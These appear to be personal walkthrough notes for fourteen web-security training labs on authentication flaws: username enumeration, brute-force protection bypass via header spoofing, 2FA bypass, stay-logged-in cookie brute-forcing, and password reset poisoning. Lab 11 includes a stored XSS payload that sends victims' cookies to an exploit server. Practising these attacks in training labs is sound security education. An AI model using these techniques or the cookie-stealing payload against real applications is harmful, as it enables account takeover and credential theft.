# Lab 1: Username enumeration via different responses

- Enumerate username
  - valid username -> application returns 'Incorrect password' message, takes longer to respond than the others
  - invalid username -> application returns 'Invalid username' message
- Enumerate password via different responses
  - valid password -> HTTP 302
  - invalid password -> HTTP 200

# Lab 2: Username enumeration via subtly different responses

- Test an invalid username and password
  - the application returns 'Invalid username or password.' error message
- Enumerate username
  - Settings -> Grep-Extract -> highlight the error message
  - there is a subtle difference in responses: a valid username returns "Invalid username or password" without the `.` at the end; an invalid username returns the original error message (with the `.`)
- Enumerate password
  - valid password -> HTTP 302
  - invalid password -> HTTP 200

# Lab 3: Username enumeration via response timing

- Test an invalid username and password
  - after 5 incorrect attempts, the application blocks the IP *(the `X-Forwarded-For` header is supported, which can be used to spoof the IP address and bypass the IP-based brute-force protection)*
- Add `X-Forwarded-For`, enumerate username, select **Pitchfork attack**
  - pay particular attention when the username is valid: entering a very long password (~100 characters) makes the application take longer to respond than the others
  - add a payload position to `X-Forwarded-For` and username; in the response column, the valid username takes longer to respond than the others (repeat a few times to confirm)
- Add `X-Forwarded-For`, enumerate password, select **Pitchfork attack**
  - valid password -> application returns HTTP 302
  - invalid password -> application returns HTTP 200

# Lab 4: Broken brute-force protection, IP block

- Test valid username and password
  - application returns HTTP 200
- Analyze the IP block behavior
  - testing username `carlos` with an invalid password, the application blocks the IP for 1 minute after 3 incorrect attempts
  - the failed login counter resets if a successful login occurs before the 3-attempt limit is reached
- Use **Pitchfork attack**: log in with `wiener:peter` once, enumerate the password for `carlos` two times, and repeat; set **Resource Pool** to 1

# Lab 5: Username enumeration via account lock

- Analyze the application behavior
  - testing an invalid username and password, the application returns the generic error message 'Invalid username or password.'
- Enumerate username
  - add a payload position to `username`, and add a blank payload position at the end of `password`, like the following:

    `username=§invalid-username§&password=example§§`

  - use **Cluster bomb attack**, add a wordlist for username, and use the Null payload for password, set to repeat each username 5 times
  - one row's `Length` column is longer than the others, with the error message `You have made too many incorrect login attempts. Please try again in 1 minute(s).`
- Send the request to Intruder, enumerate the password
  - use **Sniper attack**, add a payload position to password, use Grep-Extract to highlight the error message — a couple of rows will not contain it

# Lab 6: Broken brute-force protection, multiple credentials per request

- Analyze the application's authentication mechanism
  - receives credentials in `JSON` format: `{"username":"carlos","password":"nothing"}`
- The application accepts an array of passwords in a single request
  - change the payload to `"username":"carlos", "password":["nothing", "123456", ...]`, copy the `session` value from the HTTP 302 response, replace it in the Application tab, change `/login` to `/my-account`, and refresh the page

# Lab 7: 2FA simple bypass

- Analyze 2FA authentication behavior
  - the application prompts for credentials on `/login`, then requests the email verification code on a separate `/login2` page
  - after completing the first step, the user is already logged in before entering the code in the second step
    - sometimes the application doesn't check the second step to confirm the verification code before loading the page
- Skip the second step directly
  - enter the user's credentials on the `login` page
  - skip the second step and access a logged-in-only page by changing `/login2` to `/my-account`

# Lab 8: 2FA broken logic

- Analyze 2FA authentication behavior
  - the application prompts for credentials on the `login` page: `username=carlos&password=qwerty`
  - it then assigns a cookie related to the account: `Set-Cookie: account=carlos` -> `Cookie: account=carlos`
  - it prompts the user for the verification code received via email: `Cookie: account=carlos ... verification-code=123456`
  - the application doesn't verify that the same user is completing both steps, allowing an attacker to brute-force the 2FA code
- Brute-force the verification code
  - log in with a valid `username` and `password`
  - when the application assigns the username to the cookie, change it to mine and resend the request
  - change the username to mine, then brute-force the verification code

# Lab 9: 2FA bypass using a brute-force attack

- Analyze 2FA authentication behavior
  - the application prompts for `username` and `password`, then for the 2FA code
  - after two incorrect attempts, the application logs the user out
- Brute-force the verification code
  - chain `GET /login`, `POST /login`, `GET /login2` to automate the process
  - in Burp: `Settings` -> `Sessions` -> `Session Handling Rules` -> `Add`; in the rule editor, go to `Scope` -> select `Include all URLs` -> back to `Details` -> `Rule Action` -> `Add` -> `Run a macro`
  - add the following 3 requests:
    - `GET /login` -> get the login form
    - `POST /login` -> send the user's credentials
    - `GET /login2` -> get the 2FA form
  - `Test macro` -> `OK` -> `OK`
- Send `POST /login2` containing the mfa-code to brute-force it
  - click **Resource Pool**, set to 1
- Repeat the attack until a valid 2FA code is found — the code resets while the attack runs, so a new code may be one Intruder has already tried

# Lab 10: Brute-forcing a stay-logged-in cookie

- Analyze the 'Stay logged in' function
  - the application sets `Set-Cookie: stay-logged-in=d2llbmVyOjUxZGMzMGRkYzQ3M2Q0M2E2MDExZTllYmJhNmNhNzcw`; Burp's Inspector shows `stay-logged-in` is Base64-encoded
  - `d2llbmVyOjUxZGMzMGRkYzQ3M2Q0M2E2MDExZTllYmJhNmNhNzcw` -> `wiener:51dc30ddc473d43a6011e9ebba6ca770`
  - using `https://crackstation.net/` to identify the hash as MD5, deducing the cookie structure: `base64(username+':'+md5HashOfPassword)`
- Brute-force the `stay-logged-in` cookie
  - send the `GET /my-account?id=carlos` request to Intruder
  - in **Payload processing**, add the rules sequentially:
    - Hash: `MD5`
    - Add prefix: `carlos:`
    - Encode: `Base64-encode`
  - configure a **Grep-Match** rule for the string 'Update email'
  - start the attack, then use the `stay-logged-in` cookie to log in as Carlos

# Lab 11: Offline password cracking

- Steal the `stay-logged-in` cookie via Stored XSS
  - submit the following payload in the comment section to exfiltrate cookies to the exploit server:

    `<script>document.location='//YOUR-EXPLOIT-SERVER-ID.exploit-server.net/'+document.cookie</script>`

  - check the exploit server's access log to retrieve Carlos' encoded cookie: `stay-logged-in='Y2FybG9zOjI2MzIzYzE2ZDVmNGRhYmZmM2JiMTM2ZjI0NjBhOTQz'`
  - decode the cookie to reveal the format (identical to Lab 10): `base64(username+':'+md5HashOfPassword)`

# Lab 12: Password reset broken logic

- Analyze the password reset function
  - the application sends a reset password email; the reset link contains `temp-forgot-password-token=xyz` as a URL query parameter
  - the `POST /forgot-password?temp-forgot-password-token` request contains `temp-forgot-password-token=xyz` in both the header and body; deleting both token values, the application still accepts it and responds with `302` — meaning it doesn't check the reset token in this request
- Reset password for Carlos
  - enter `carlos` or `wiener` in the forgot password function
  - delete `temp-forgot-password-token=xyz` in both header and body, replace username `wiener` with `carlos`, and choose an arbitrary password

# Lab 13: Password reset poisoning via middleware

- Analyze the reset password function
  - in this lab, the `POST /forgot-password?temp-forgot-password-token` request doesn't contain `username`, but the reset token exists in both the URL and the body; deleting and resending it gets rejected — meaning the application checks the token to verify the user
  - however, the application supports the `X-Forwarded-Host` header, which can be used to point the dynamically generated reset link to an arbitrary domain
- Reset password for Carlos
  - add `X-Forwarded-Host: exploit-0a7f00410494bdd480e50c59019600a9.exploit-server.net/`, and change the username from `wiener` to `carlos` in the `POST /forgot-password HTTP/2` request
  - access the exploit server's log to get Carlos's reset token
  - replace both reset tokens in the `POST /forgot-password?temp-forgot-password` request, and change the password to an arbitrary value (or copy the reset link from the email client, swap in Carlos's token, and load it in the browser)

# Lab 14: Password brute-force via password change

- Analyze the password change function
  - the user doesn't need to enter a username — the application submits it as a hidden input
  - invalid current password + matching new passwords -> the application logs the user out and locks for 1 minute
  - invalid current password + two different new passwords -> responds with 'Current password is incorrect'
  - valid current password + two different new passwords -> responds with 'New passwords do not match'
- Brute-force Carlos's password based on the response message
  - use `POST /my-account/change-password` to brute-force: change the username from `wiener` to `carlos`, use two different new passwords, and add a payload position to Carlos's current password
